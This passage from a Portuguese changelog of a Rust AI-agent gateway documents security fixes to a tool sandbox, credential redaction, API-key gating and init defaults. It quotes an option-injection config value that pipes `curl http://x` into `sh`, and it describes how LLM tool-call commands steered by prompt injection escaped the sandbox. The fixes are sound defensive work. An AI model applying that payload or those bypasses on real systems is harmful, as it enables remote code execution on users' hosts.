  alts de Discord) um atacante persistente consegue queimar cada codigo novo — DoS do
  pareamento, nao do bot — e o dono fica sabendo pelo `/pair`. Fica de fora, de
  proposito: escopar o codigo pelo canal de origem (`claim()` segue ignorando o
  `channel_id`) — a allowlist e global por instalacao e isso e decisao de produto.
- **`deny.toml` fecha o ignore de RUSTSEC-2024-0388 (`derivative` unmaintained), residual do bump do poise 0.6.2 -> 0.7.0 (#1202).** O poise 0.7.0 trocou `derivative` por `derive-where`; a crate sumiu do `Cargo.lock` e o `ignore` correspondente virou configuracao morta suprimindo um advisory que ja nao se aplica — o tipo de entrada que depois esconde uma reintroducao real. Sem espelho em `.cargo/audit.toml` (o ID nunca esteve la). Comentario de `Cargo.toml` sobre a feature `native_tls_backend` do poise atualizado de `0.6.x` para `0.7.x` (so o numero mudou, a razao documentada continua valendo).
- **`rustls` atualizado para 0.23.45, corrigindo RUSTSEC-2026-0285 (#1206).** O
  advisory (TLS 1.3 handshake messages aceitas incorretamente entre fronteiras
  de nivel de criptografia, severidade 5.3/medium) foi publicado em 2026-09-14
  contra a versao `0.23.40` ja fixada no `Cargo.lock`. Bump transitivo via
  `cargo update -p rustls --precise 0.23.45` (dependencia de `reqwest`/
  `rustls-tls` usada pelo gateway e pelas crates que fazem chamadas HTTP de
  saida); `aws-lc-rs`/`aws-lc-sys`/`rustls-webpki` acompanharam a atualizacao.
- **O sandbox por tool passa a conter o comando de verdade — metacaractere de
  shell nao escapa mais para o host (correcao da #1222).** A primeira versao do
  `SandboxPolicy::wrap_command` montava a linha do `docker run` citando o
  comando com `{:?}`, o `Debug` do Rust. `escape_debug` parece quoting mas nao
  e: ele escapa `"`, `\` e caracteres de controle, e nao toca em `$` nem em
  crase. Como o `BashTool` entrega a linha inteira ao shell do host
  (`sh -c <linha>`), um comando contendo `$(...)` ou crase era expandido pelo
  **host**, antes de o `docker run` sequer existir. O container recebia apenas
  o resultado da expansao.
  O efeito e o oposto do proposito da funcionalidade: `--network none`,
  `--security-opt no-new-privileges` e o mount do workdir seguiam todos
  presentes na linha de comando e todos irrelevantes, porque o comando do
  atacante nunca chegava a entrar no container. E a entrada e alcancavel: o
  comando vem de tool call do LLM, que o proprio projeto ja trata como
  influenciavel por injecao indireta de prompt (#1213). Fail-closed quando o
  backend falta, fail-open no conteudo do comando — a combinacao pior, porque
  o operador liga `mode: all` e passa a confiar numa contencao que nao existe.
  O mesmo valia para o `cwd`, interpolado sem aspas em `-v {cwd}:{cwd}`: um
  diretorio com `;` virava comando extra no host, e um com espaco simplesmente
  quebrava o `docker run`.
  Agora `command`, `cwd`, `image` e o host do `ssh` passam por `sh_quote`,
  quoting POSIX com aspas simples (`'\''` para a aspa interna) — dentro de
  aspas simples o shell nao expande nada. O ramo `ssh` leva **duas** camadas,
  porque o `ssh` nao entrega argv ao host remoto: ele remonta uma string que o
  shell remoto reparseia, entao uma camada morre em cada lado.
  A lacuna real era de teste: os onze testes existentes afirmavam que as flags
  de hardening estavam presentes na string, e nenhum afirmava que um
  metacaractere ficava **inerte**. Os novos testes executam a string por um
  shell de verdade e conferem que o comando chega como uma unica palavra
  literal — inclusive um que falha de proposito se alguem "simplificar" o
  quoting duplo do `ssh`.
  De quebra, `fail_closed_backend_ausente` deixou de depender de haver cliente
  `ssh` instalado: ele fazia `.unwrap()` no retorno e quebrava em qualquer
  maquina sem ssh; agora asserta explicitamente os dois desfechos possiveis,
  em vez de pular em silencio.
- **`agent.sandbox.mode = all` passa a dizer o que NAO cobre (#1225 S2, parte segura).**
  O docstring de `SandboxMode::All` prometia "toda tool shell-listada roda no sandbox", e
  so o `BashTool` consulta a policy: `run_tests` (cargo/flutter/npm/python), `git_diff`,
  `code_review` e `repo_search` spawnam no host sem olhar `mode` nenhum. Quem ligava `all`
  esperando "nada roda no host" estava enganado sobre quatro tools, e fora de um paragrafo
  do threat model nada no produto dizia isso. Agora a lista e uma constante publica
  (`garraia_agents::sandbox::HOST_ONLY_SPAWNING_TOOLS`, espelhada em
  `garraia_config::sandbox::TOOLS_SO_NO_HOST` porque config nao depende de agents), dita
  em tres lugares que o operador ve: os docstrings de `SandboxMode::All`/`Allowlist`; um
  `warn!` unico por processo (`avisa_cobertura_do_sandbox`) na subida do gateway, do
  `garra chat` e do `garra mcp-server` com a tool `garra_agent` ligada (so nomes de tool,
  nenhum valor de config) — separado da construcao da policy de proposito, porque no MCP
  `sandbox_policy_from` roda a cada chamada de `garra_agent` e o aviso sairia por chamada;
  e um Warning do `garra config check` quando uma dessas quatro aparece em
  `sandboxed_tools`/`elevated`, nomeando a tool, o que o sandbox cobre e o proximo passo.
  So quando listada: `--strict` promove Warning a exit 2, e a secao recomendada
  (`mode = all` + docker) continua saindo com exit 0.
  A constante e presa por um teste que varre `crates/garraia-agents/src/tools/`: toda tool
  com `Command::new` em codigo de producao tem de estar na lista OU chamar
  `sandbox.wrap_command(`, e nada pode estar nas duas. Quando a metade estrutural da S2
  rotear uma delas pelo sandbox, o teste obriga a tira-la da lista — e a documentacao nao
  volta a prometer o contrario do codigo. Um segundo teste, no gateway (a unica crate que
  ve as duas), confere o espelho da config. Rotear as quatro tools pelo sandbox continua
  na #1225.
- **Sandbox: valor de config que comecaria com `-` deixa de virar OPCAO do `ssh`/`docker`
  (#1225).** O `sh_quote` da #1231 garante que o comando chegue como **um token** — o que
  barra injecao de comando e nao barra injecao de *opcao*. Na linha
  `ssh {host} -- sh -lc …` o host fica **antes** do `--`, entao um
  `agent.sandbox.ssh_host: "-oProxyCommand=curl http://x|sh"` continua sendo um token so e
  o `ssh` o le como flag: o comando do atacante executa no host **local**, ja depois de o
  `safety_gate` ter aprovado outra coisa. O mesmo vale para `agent.sandbox.image`, que e
  posicional do `docker run` e desloca tudo que vem depois.
  Nenhum host de verdade e nenhuma imagem de verdade comeca com `-`, entao a defesa e
  recusar, em tres camadas: o `sandbox_policy_from` nao constroi backend nenhum (imagem
  cai no default) com um `warn!` que **nunca** loga o valor, o proprio `wrap_command`
  recusa fail-closed, e o `garra config check` reporta Error — este ultimo e comando
  opt-in, nao gate de boot (nada no boot do gateway chama o `run_check`), entao quem
  garante a propriedade sao as duas primeiras, que rodam sempre. O guard do wrap fica antes do
  `is_available()`, para que num host sem cliente `ssh` o erro de backend ausente nao
  mascare o de injecao de opcao. O conserto estrutural, montar argv em vez de uma linha de
  shell, fica como tracking na #1225 (slices S2/S3), como ja recomendado na #1231.
- **Sandbox fora de unix passa a falhar fechado (#1225).** O `BashTool` escolhe
  `powershell -Command` no Windows e receberia uma linha com quoting POSIX, que o
  PowerShell nao reparseia da mesma forma (la a aspa simples escapa como `''`). Antes isso
  era so uma nota de documentacao: a contencao parecia ligada e nao continha. Agora o
  `wrap_command` devolve erro e o `config check` reporta Error quando a secao esta ligada
  em `cfg!(windows)`.
- **Sandbox que esta ligado e inerte passa a ser reportado (#1225).** Aviso quando
  `mode: all` tem `bash` em `elevated` — como so a tool `bash` e envolvida hoje, isso
  equivale a `mode: off` com passos extras — e quando uma entrada de `sandboxed_tools` ou
  `elevated` nao e uma tool que o sandbox saiba envolver; o finding nomeia a entrada,
  porque apontar o typo (`Bash`, `run_tests`) e a razao de ele existir. Nomes agora sao
  trimados na conversao, entao `" bash"` vindo de uma lista YAML deixa de ser um item que
  existe no arquivo e nao existe para o codigo; caixa NAO e normalizada, porque o registry
  de tools e case-sensitive e "consertar" escondia o erro.
- **O aviso de que `backend: ssh` nao e contencao virou incondicional (#1225).** Antes so
  aparecia junto com `network_disabled`/`mount_workdir` ligados; quem desligava os dois
  passava a ver um `config check` limpo para uma configuracao que executa comandos numa
  maquina remota com rede e disco inteiros. A palavra "sandbox" na chave promete o que
  este backend nao faz, entao o operador le isso uma vez sempre.
- **Comando do sandbox deixa de ir inteiro para o log (#1225).** O caminho sandboxado
  virou alcancavel com esta serie, e o que ele registrava era a linha de shell crua
  escrita pelo LLM — que o projeto ja trata como influenciavel por injecao indireta de
  prompt (#1213) e que pode carregar credencial. Agora ela passa por
  `garraia_security::redact_secrets`, tem todo caractere de controle neutralizado e e
  truncada em 120 chars (nessa ordem: truncar antes poderia partir uma sequencia ANSI ao
  meio e deixar um OSC sem terminador, e ai o terminal de quem le o log engole as linhas
  seguintes).
  **O que a redacao NAO cobre, dito aqui para ninguem ler garantia onde ha ressalva:** o
  `redact_secrets` e lista fechada de formatos conhecidos (`sk-`, `ghp_`, `xoxb-`, JWT,
  AKIA, Telegram, senha em connection string). Segredo em formato generico — senha passada
  por flag, variavel de ambiente com valor opaco, cabecalho com token nao reconhecivel —
  passa inteiro, e o unico limite que sobra e a truncagem. Por isso o caminho de sucesso
  loga em `debug!` e nao em `info!`: ate esta serie ele era inalcancavel, entao em `info!`
  todo comando sandboxado passaria a ir para o log no nivel padrao, o que seria exposicao
  nova. O `error!` do fail-closed fica, porque ali o evento e a recusa.
- **O sandbox por tool passa a ser alcancavel pelo operador — `agent.sandbox`
  (#1225).** A contencao entregue na #1222 (e corrigida na #1231) existia
  inteira: `SandboxPolicy`, `SandboxMode`, `SandboxBackend`, `wrap_command`
  com quoting POSIX, fail-closed quando o backend falta, e onze testes
  unitarios verdes. E nenhuma instalacao conseguia liga-la. Os tres
  construtores de producao do `BashTool` fixavam `SandboxPolicy::default()`
  (= `off`), `set_sandbox_policy` so era chamado pelos proprios testes do
  modulo, e a chave de config que as mensagens de erro citavam
  (`tools.sandbox.backend`, `tools.sandbox.mode`) nao existia em lugar nenhum
  do schema — `grep -ri sandbox crates/garraia-config/src/` nao devolvia nada.
  Uma funcionalidade de seguranca que so os testes dela conseguem exercitar
  nao e uma funcionalidade; e uma que parece existir no changelog.
  Agora ha a secao `agent.sandbox` (`mode`, `backend`, `image`, `ssh_host`,
  `sandboxed_tools`, `elevated`, `mount_workdir`, `network_disabled`), lida
  nos tres pontos de producao pela MESMA funcao
  (`garraia_gateway::bootstrap::sandbox_policy_from`), como ja acontece com
  os adapters de hardware: gateway, `garra chat` e `garra mcp-server` (tool
  `garra_agent`) nao podem discordar sobre onde um comando roda. O caminho MCP
  e o que mais ganha —
  la nao existe canal de confirmacao humana, entao o sandbox e a unica camada
  que pode conter o que passa do tier arriscado.
  Secao ausente continua sendo `mode: off`: zero mudanca de comportamento
  para quem ja tem config, e ha teste afirmando que o default da secao e
  byte a byte o `SandboxPolicy::default()`.
- **`garra config check` passa a recusar sandbox que parece ligado e nao
  esta (#1225).** Erro quando `mode != off` sem `backend` (todo comando falha
  fechado, o que e seguro e inutil) e quando `backend: ssh` esta sem
  `ssh_host`. Aviso quando `backend: ssh` vem com `network_disabled` ou
  `mount_workdir` ligados, dizendo com todas as letras que o backend SSH e
  execucao remota e nao sandbox, e que ele ignora os dois campos; quando
  `elevated` (as tools que escapam e rodam NO HOST) esta preenchido sem
  `tool_confirmation_enabled`; e quando `mode: allowlist` vem com
  `sandboxed_tools` vazio, que sandboxa exatamente nada. Nenhum finding ecoa
  o `ssh_host`, e ha teste so para isso.
- **Documentado o que cada backend realmente garante (#1225).**
  `docs/security/threat-model.md` ganhou a secao 5.13 com a tabela backend x
  garantia (rede, sistema de arquivos, privilegios, onde roda, o que NAO
  cobre) e tres limites que estavam so no codigo: hoje somente a tool `bash` e
  envolvida — `run_tests`, `git_diff`, `code_review` e `repo_search` seguem
  nascendo no host mesmo com `mode: all`; o backend `ssh` isola o host local e
  nada mais; e na pratica isto e unix, porque no Windows o bash tool usa
  `powershell -Command` e nao reparseia o quoting POSIX do wrap. O
  `config.hardened.example.yml` traz o exemplo com os mesmos avisos, e
  `/api/settings` mostra `security.sandbox_mode` e `security.sandbox_backend`
  como leitura (o PATCH da rota ainda e dry-run, entao um controle de
  contencao nao pode aparecer como editavel la). As mensagens de erro do
  `wrap_command` foram corrigidas para a chave que passa a existir.
- **Sandbox: `backend: ssh` passa a recusar fail-closed a policy que nao consegue
  honrar (#1225 S3, ADR 0019).** O ramo SSH do `wrap_command` monta
  `ssh <host> -- sh -lc ...` e nada mais — nao existe `--network none` nem mount do
  `cwd` numa sessao ssh —, e ate aqui ele simplesmente **ignorava**
  `agent.sandbox.network_disabled` e `agent.sandbox.mount_workdir`. Como o default das
  duas e `true`, um `agent.sandbox` com `backend: ssh` e `ssh_host` e mais nada lia como
  "rede desligada, workdir contido" quando nenhuma das duas era verdade: fail-open por
  omissao, na chave que promete contencao. O `garra config check` so avisava.
  Agora a recusa mora no proprio `wrap_command` — o ponto unico por onde gateway,
  `garra chat` e `garra mcp-agent` passam, e que tambem cobre policies montadas por
  codigo sem passar por config nenhuma: enquanto qualquer uma das duas flags estiver
  `true`, a tool `bash` responde erro claro nomeando a chave real e a acao, e nenhuma
  linha `ssh ...` e montada. A checagem roda antes do `is_available()`, para que num host
  sem cliente ssh o erro de "backend nao encontrado" nao mascare este. O
  `sandbox_policy_from` NAO desliga as flags nem rebaixa o modo por conta propria — passa
  tudo intacto e emite `warn!` no boot (sem o host) para o problema ter nome antes do
  primeiro comando recusado. O `garra config check` sobe de Warning para **Error**, um por
  chave ligada, com a mesma mensagem.
  A unica forma de `ssh` passar e `agent.sandbox.network_disabled = false` **e**
  `agent.sandbox.mount_workdir = false` explicitos: o `false` e o reconhecimento do
  operador de que ssh e execucao remota SEM isolamento de rede nem de mount. `docker` e
  `podman` honram as duas e nao sao afetados. A superficie `agent.sandbox` entrou depois
  da v0.4.2 e nao saiu em release, entao nao ha migracao para ninguem. Tabela de garantias
  por backend em `docs/security/threat-model.md` secao 5.13 atualizada, com o exemplo minimo de
  config ssh que passa.
- **Multipart acima de 16 MiB passa a ter checksum SHA-256 verificado por
  parte pelo servidor (#1229).** O `put_stream` do `S3Compatible` nao
  declarava algoritmo nenhum no `create_multipart_upload`, deixava o SDK
  carimbar um CRC32 default em cada `upload_part` e mandava so ETags no
  `complete`: tres pontos do mesmo upload discordando sobre o que deveria ser
  verificado, num caminho que nenhum teste jamais exercitou de verdade
  (#1230). Agora os tres declaram SHA-256, o mesmo algoritmo que o `put` de
  uma parte so ja usava, e o servidor recusa a parte cujos bytes nao batam com
  o digest declarado. `S3Compatible::new` tambem passa a FIXAR
  `request_checksum_calculation` em `WhenSupported` depois de herdar a config
  do ambiente, para que `AWS_REQUEST_CHECKSUM_CALCULATION=WHEN_REQUIRED` no
  deploy nao consiga rebaixar a garantia — os checksums que importam sao
  explicitos por operacao e o SDK ja os respeita, entao o pin cobre as
  operacoes sem algoritmo nomeado e a regressao futura em que alguem remova o
  `.checksum_sha256(...)`. O checksum composto do S3 (`<digest>-<n>`) e o ETag
  do multipart continuam nunca aparecendo como `etag_sha256`: esse campo e
  sempre o SHA-256 do arquivo inteiro.

  Junto vem o que faltava para conseguir enxergar falha nesse caminho. O
  mapeamento de erro do backend S3 descartava codigo e mensagem do servidor —
  o `Display` de `SdkError` rende literalmente "service error", entao um
  `NotImplemented` (HTTP 501) chegava ao log como
  `Backend("s3 put_object: service error")` e nao dizia nada. Agora carrega
  codigo, mensagem e status HTTP, sem expor URI assinada nem header de
  credencial; de quebra, um 404 de `HEAD` sem codigo de erro no corpo passa a
  virar `NotFound` pelo status, para `exists` responder `false` em vez de
  erro. E o teste de SSE parou de so confiar no eco do MinIO: le de volta o
  `x-amz-server-side-encryption` do objeto gravado, ou cai.
- **A isencao por `.` da redacao de stderr entregava a chave inteira
  (#1238).** A regra poupava uma sequencia longa quando ela continha `.` ou
  `@`, marcas que nenhum alfabeto base64 produz. So que `.` e `=` estavam os
  dois DENTRO da sequencia, entao `state.creds=<chave>` era UMA sequencia so:
  o ponto do nome vizinho a isentava e a credencial saia junto. E o mesmo
  mecanismo ja documentado para `-`/`_` — "um nome de chave vizinho cola na
  sequencia" —, que so nao tinha sido aplicado ao `.`. Medido sobre 2000
  chaves de 32 B por celula, nos dois alfabetos: `creds.noiseKey=<chave>` e
  `at state.creds=<chave>` entregavam a chave INTEIRA em 100% dos casos,
  enquanto os dois contextos ja medidos (`noiseKey=` e `npm ERR! _auth=`)
  seguiam em 0%. A forma nao vem do `bridge.mjs`, que nao tem `console.*`;
  vem de um `throw` de dentro do Baileys, de modulo de terceiro ou de
  template literal com caminho de propriedade. Agora `.` e `@` sao
  separadores e nao marcas de isencao: a isencao vale por SEGMENTO, e os
  quatro contextos caem para 0%, com o maior pedaco em claro em ~1,3
  caractere. A lista de separadores nao cresce alem desses dois, porque cada
  candidato quebra um alfabeto inteiro — medido, `-`/`_` separando entregam
  ~62% das chaves url-safe e `/` separando entrega ~35% das chaves do base64
  padrao. O preco, medido sobre um corpus de 14 linhas reais de erro de
  Node/npm: 10 saem identicas e 4 perdem UM segmento do meio do caminho; em
  tres delas some o prefixo de instalacao e fica a parte informativa
  (`@whiskeysockets/baileys/lib/index.js:42:7`), e numa delas o segmento de
  40 caracteres que some e o proprio nome do modulo. O novo caso ganhou teste
  de ponta a ponta no call site, com processo de verdade.
- **A nota sobre os limites da varredura do fonte prometia completude que a
  medicao desmente (#1238).** Ela dizia que `#[serde(transparent)]` era "o
  unico caminho" que nem a allowlist de `expose()` nem a varredura de macro
  enxergam. Sao pelo menos tres, e os outros dois foram plantados e medidos:
  um `impl Deref<Target = str>` mais um `let cru: &str = b;` logado noutro
  arquivo passa 107/107 verdes, e o campo cru renomeado dentro do proprio
  `session.rs` (`let cru = &self.0;` e depois `%cru`) tambem passa 107/107 —
  o `.0` da lista de proibidos so e consultado dentro do bloco da macro, entao
  o controle `%self.0` direto ficava vermelho e o renomeado passava. Nenhum
  dos dois e vazamento vivo: os dois exigem codigo novo escrito e revisado. A
  familia certa e "qualquer conversao de tipo que produza `&str`", e a nota
  agora diz isso. Fecharam-se os dois: os `impl` que mencionam `SessionBlob`
  e o derive do tipo passaram a ter allowlist de DECLARACAO — porque a
  conversao acontece no tipo, e o call site que a dispara e indistinguivel de
  qualquer outro `let` — e o campo cru ganhou a mesma regra invertida que o
  `expose()` ja tinha, com allowlist por linha inteira. A serializacao
  transparente segue sendo buraco conhecido, de proposito e por escrito.
- **A redacao do stderr da ponte deixava metade de uma credencial passar
  (#1238).** Ela varria sequencias de `[A-Za-z0-9+=]`, com a barra de fora
  para nao redigir caminhos de arquivo. So que a barra faz parte do alfabeto
  base64 padrao e aparece a cada ~64 caracteres, entao ela quebrava a propria
  chave em pedacos curtos demais para serem cortados. Medido sobre 2000 chaves
  de 32 B: o maior pedaco em claro tinha 17 dos 44 caracteres em media, e em
  35% dos casos metade ou mais da chave sobrevivia; o teto de 240 caracteres
  por linha nao ajudava, porque 240 caracteres tambem sao 240 caracteres de
  credencial. A sequencia agora inclui `/`, `.`, `@`, `-` e `_`, e so e
  poupada quando tem `.` ou `@` — extensao de arquivo ou escopo de pacote
  npm, que nenhum alfabeto base64 produz. Com isso o vazamento cai para ruido
  (~1,3 caractere) tanto no base64 padrao quanto no url-safe, em quatro
  contextos diferentes, e os caminhos que a cauda existe para mostrar
  continuam legiveis. Isentar tambem `-` e `_`, que caminho real tem, seria a
  escolha obvia e e a errada: medido, `npm ERR! _auth=<chave>` volta a vazar
  os 44 de 44 caracteres em 100% dos casos, porque o `_` do nome do campo
  entra na mesma sequencia e isenta a chave junto. Isentar `/` "junto de"
  `-`/`_` tambem nao serve: a chave em base64 padrao traz a propria barra, e o
  vazamento inteiro volta em 48,8% dos casos. O preco aceito e um falso
  positivo conhecido — caminho longo sem ponto e sem `@` vira `<redigido>`.
- **A redacao passou a ser exercitada nos dois lugares em que ela e aplicada
  (#1238).** Ela tinha teste como funcao pura e nenhum nos dois call sites:
  neutralizar os dois — devolver a linha crua em vez da redigida — desfazia a
  correcao inteira com a suite toda verde. Agora ha um teste de ponta a ponta
  para cada um, com processo de verdade cuspindo material de credencial no
  stderr.
- **A varredura do proprio fonte ficava cega a partir de um `#[cfg(test)]`
  sobre item sem chave (#1238).** Ela ligava o modo "apaga" ao ver o atributo
  e so o desligava na primeira linha com `}`. Sobre `mod tests;`, `use …;`,
  `const …;` ou `static …;` — item que fecha em `;` e nunca abre bloco — o
  modo seguia apagando **producao** ate topar com uma chave de fechamento
  qualquer, la adiante. As tres varreduras do modulo leem esse mesmo texto,
  entao ficavam cegas juntas e a comparacao entre elas continuava batendo:
  verde com bug. `mod.rs` ja tem um `#[cfg(test)] mod source_scan;` na
  arvore — o dano era zero so porque ele esta na ultima linha do arquivo, e
  move-lo para o topo cegaria o arquivo inteiro sem nenhum teste piscar. A
  primeira correcao cobriu so o atributo em linha propria; com atributo e item
  na MESMA linha (`#[cfg(test)] use std::fmt;`) o furo continuava aberto, e
  aninhado dentro de um `mod` ele escapava tambem da guarda que olhava so a
  coluna 0. Agora o cortador trata o resto da linha do atributo, e a guarda
  alcanca item de producao em qualquer profundidade — por indentacao, e nao
  contando chaves, para nao errar junto com o que ela vigia.
- **Um comentario no FIM da linha do `#[cfg(test)]` ainda cegava a varredura
  (#1238).** A correcao anterior tratava comentario no COMECO da linha e nao
  no fim: em `#[cfg(test)] use std::fmt; // so no teste` o texto termina em
  `teste` e nao em `;`, entao o item ficava pendente, a linha seguinte era
  julgada como se fosse ele, e a primeira que abrisse chave ligava o modo
  "apaga" sobre producao. Medido com as funcoes reais, as duas varreduras
  voltavam zero achado sobre um `expose()` plantado. A guarda que deveria ser
  a segunda opiniao ficava MUDA quando o item apagado comecava com
  `pub(crate)`, comum nesta crate: a lista de prefixos tinha `pub ` e nao
  `pub(`. Agora o comentario de fim de linha e cortado respeitando literais —
  contar aspas, a solucao obvia, quebra tanto `"http://x"` quanto
  `const S: &str = "a // b";` — e a lista de prefixos ganhou `pub(`, `mod`,
  `use` e `unsafe`, de modo que qualquer falha residual apareca alto. A guarda
  passou a examinar 293 itens de producao contra 258. O buraco era latente: a
  arvore nao tinha nenhum caso.
- **A regra invertida do `expose()` deixou de poder sumir em silencio
  (#1238).** Numa arvore sem violacao, "zero achados" nao distingue regra viva
  de regra ausente, e arrancar a allowlist inteira deixava o teste verde. O
  caso negativo virou texto plantado dentro do proprio teste — incluindo o
  `let s = blob.expose(); let t = s;` que motiva a inversao existir. E
  `SessionBlob::expose()` virou `pub(crate)`: o compilador passa a impedir de
  graca o que a allowlist textual impedia com esforco.
- **A cauda do stderr do Node deixa de sair verbatim no terminal (#1238).** Ela
  e a unica saida crua de ferramenta externa do fluxo de vinculo do WhatsApp, e
  nada a redigia: o lado JS redige JID e digitos, mas nao base64 de credencial,
  e um `throw` vindo de dentro da biblioteca nem passa por la. Agora sequencias
  longas que parecem material cifrado viram `<redigido: N caracteres>` e a
  linha tem teto de comprimento, sem perder o que a cauda existe para mostrar
  (caminho de arquivo, nome de modulo, numero de linha).
- **A varredura que impede log de sessao passou a ser uma regra fechada
  (#1238).** Ela reprovava uma lista de macros conhecidas; um `eprintln!` ou um
  `tracing::event!` com o valor da sessao passavam, e nenhuma varredura de
  macro alcancaria `let s = blob.expose(); let t = s;`. A regra foi invertida:
  toda ocorrencia de `SessionBlob::expose()` no codigo de producao do modulo
  precisa estar numa allowlist de call sites nomeados — hoje ha exatamente
  dois. O parser tambem deixou de ficar cego quando o fonte tem um literal de
  char com aspa dentro (`b'"'`), que invertia todas as fronteiras de literal
  e fazia o arquivo inteiro render zero bloco, em silencio.
- **A conta da sessao recusa nomes de dispositivo do Windows (#1238).**
  `con`, `prn`, `aux`, `nul`, `com1`-`com9` e `lpt1`-`lpt9` casavam a allowlist
  `[A-Za-z0-9_-]` e nao podem virar diretorio no Windows. A recusa e
  case-insensitive e da um erro que diz o que houve, em vez de um
  `ERROR_INVALID_NAME` opaco no meio da criacao do diretorio.
- **O gate de `gateway.api_key` passa a cobrir o plano de conversa e o A2A (#1240).**
  `POST /v1/chat/completions`, `POST /v1/messages`, `POST /v1/messages/count_tokens`
  e todo o `/a2a/*` estavam montados no mesmo router cru que `/api/*`, mas fora do
  gate, que testava so o prefixo `/api/`. A justificativa original — "`/v1/*` tem
  JWT proprio" — vale para o `rest_v1` do workspace e para o `/v1/auth/*`, e nao
  para as rotas compat OpenAI/Anthropic, que nao resolvem identidade nenhuma. Era
  fail-open de um controle que o operador tinha ligado: quem configurava a chave
  acreditava ter fechado a porta, e a superficie que executa as tools do GarraIA na
  maquina dele seguia respondendo a qualquer `curl`. O recorte agora e um conjunto
  explicito: `/api/` menos a allowlist de descoberta, mais as tres rotas de
  conversa por igualdade exata, mais `/a2a/` por prefixo. As duas rotas compat
  Anthropic aceitam a chave tambem em `x-api-key`, porque o Claude Code e o SDK da
  Anthropic nunca mandam `Authorization: Bearer`; nunca por query string.
  `/v1/models`, `/.well-known/agent.json`, `/health` e `/ping` seguem abertas.
  **Sem `gateway.api_key` configurada nada muda** — este PR nao fecha nada por
  default.

  **O socket do papagaio (`/ws/parrot`) entrou junto**, achado pela auditoria R4
  do PR. Ele executa um turno completo do agente — com as tools e a chave de LLM
  do dono — sobre a sessao persistente do Garra Desktop, e a unica guarda que
  tinha era o anti-CSRF da #1182, que passa de proposito quando nao ha header
  `Origin`, porque cliente nao-navegador (app, CLI, `curl`) nao manda um. Com a
  chave configurada e o gateway em `0.0.0.0` — o caso do app na LAN, que e o
  motivo de a chave existir — um `websocat ws://host:3888/ws/parrot` conectava
  sem credencial e dirigia o agente na maquina do dono. O irmao `/ws`, montado na
  linha de cima do `router.rs`, ja checava a chave desde a #1045. A checagem ficou
  **dentro do handler**, e nao na lista de caminhos do middleware: o middleware so
  le header, e a webview Tauri abre o overlay com `new WebSocket(...)`, que nao
  manda header — gatear a rota la fecharia o desktop em vez de autentica-lo. Como
  no `/ws`, a chave vai por `?token=` / `?api_key=` ou por bearer, com a mesma
  comparacao de tempo constante e o mesmo 401.

  **E o Garra Desktop passou a de fato mandar essa credencial**, fechando o
  outro lado do mesmo buraco: o gate acima recusava o handshake, mas o
  `ui/ws.js` conectava numa URL constante, sem token nenhum, e nao havia
  plumbing de credencial em lugar nenhum da casca Tauri. Com a chave
  configurada — o caso comum desde que o #1252 passou a gera-la sozinha em
  bind exposto — o overlay e a Chat Bar levavam 401 e caiam em reconexao
  infinita com backoff ate 30s, sem nenhum aviso ao usuario. Agora um comando
  Tauri `gateway_api_key` le a chave do **mesmo** `config.yml` que o gateway
  carregou (via `garraia_config::ConfigLoader`, o resolvedor de path canonico,
  que honra `GARRAIA_CONFIG_DIR` e o diretorio legado) e o `ws.js` a manda por
  `?token=`, no mesmo formato do `webchat.html`. A copia do config default no
  primeiro boot passou a usar esse mesmo resolvedor, em vez de remontar o path
  a mao, para que as duas pontas nunca discordem de qual arquivo vale. Sem
  chave configurada o socket conecta na URL nua, como sempre.
- **`garra init` numa VM como root nao deixa mais o gateway na internet sem credencial
  nenhuma (#1241).** O wizard escolhe `gateway.host = 0.0.0.0` sempre que a maquina parece
  server-like — e `is_server_like()` e `is_runpod || is_root`, ou seja, qualquer instalacao
  como root, nao so RunPod. Nesse caminho ele nunca escrevia `gateway.api_key` (os unicos
  `api_key` que o wizard escrevia eram os de `llm.*`), e sem chave o gate de `/api/*` e do
  `/ws` devolve todo pedido a `next` na primeira linha: sessoes, memoria, providers, logs,
  diagnosticos e o canal do agente com as tools abertos a quem alcancasse a porta. Agora,
  quando o host resolvido nao e loopback, o wizard sorteia 32 bytes do CSPRNG do sistema
  (`garraia_security::random_bytes`, o mesmo `ring` do resto do projeto) e grava em
  `gateway.api_key`. Bind em loopback (o caso do laptop) nao muda em nada: nenhuma chave
  gerada, nenhuma linha nova impressa.
- **A credencial gerada nao e impressa no terminal (#1241).** O resumo do wizard diz em que
  arquivo e em que campo ela esta, e a linha de `curl` sai com um placeholder no lugar do
  segredo. Imprimir era conveniencia e nao necessidade — a chave acabou de ser gravada no
  `config.yml` do proprio operador —, e o custo era real: scrollback do terminal, `tee` ou
  pipe da saida do `init`, captura de stdout em automacao. O CodeQL apontou esse fluxo
  (`rust/cleartext-logging`) e estava certo; a correcao foi parar de imprimir, sem entrada
  nova no ledger de supressoes. A mensagem anterior tambem afirmava "guarde agora, ela nao
  e impressa de novo", o que era falso: a chave esta no arquivo, e acreditar nisso levava
  justamente a re-rodar o wizard por panico.
- **O `config.yml` e criado ja em modo 0600 (#1241).** Antes ele nascia com
  `0666 & ~umask` — normalmente 0644 — ja contendo a credencial, e so depois
  `harden_secret_file` fazia o `chmod`. Entre as duas coisas havia uma janela em que
  qualquer usuario da maquina podia ler o segredo. Agora o modo entra no proprio `open(2)`;
  o `harden_secret_file` continua como cinto-e-suspensorio, porque no caminho de merge o
  arquivo ja existia e `mode` so vale na criacao.
- **Re-rodar o wizard e escolher "Merge / update" nao derruba os clientes ja configurados
  (#1241).** Nesse caminho a credencial gerada so entra quando a do config esta ausente ou
  em branco — a mesma normalizacao que o gate de `/api/*` usa para decidir que nao ha gate.
  Chave escolhida pelo operador nunca e sobrescrita ali, e o resumo, nesse caso, avisa do
  bind exposto sem imprimir segredo nenhum. **A opcao "Backup the existing config and write
  a new one", que e o default do menu, tem o comportamento oposto e sempre teve:** o config
  e reconstruido do zero, entao uma `gateway.api_key` que ja existia e substituida pela nova
  e os clientes antigos param de autenticar. O resumo agora diz isso em uma linha, e o valor
  anterior continua no arquivo `.bak-` gerado ao lado.
- **O boot avisa quando o bind alcanca a rede e nao ha credencial (#1241).** O gateway so
  logava "listening on". Agora, depois do bind e uma vez por processo, um `warn!` nomeia o
  endereco efetivamente ligado, o que esta aberto (`/api/*` e tambem o `/ws`, que e o canal
  do agente com as tools) e as duas correcoes (`garra init` ou `gateway.api_key` no config;
  `--host 127.0.0.1` para ouvir so localmente). A checagem roda sobre o endereco ligado, e
  nao sobre o arquivo de config, justamente para cobrir o override por `--host`/`HOST` do
  `garra start`, que o `garra config check` nao enxerga. Em `garra start -d` e
  `restart -d` o mesmo texto sai em stderr **antes** do fork: depois dele o tracing aponta
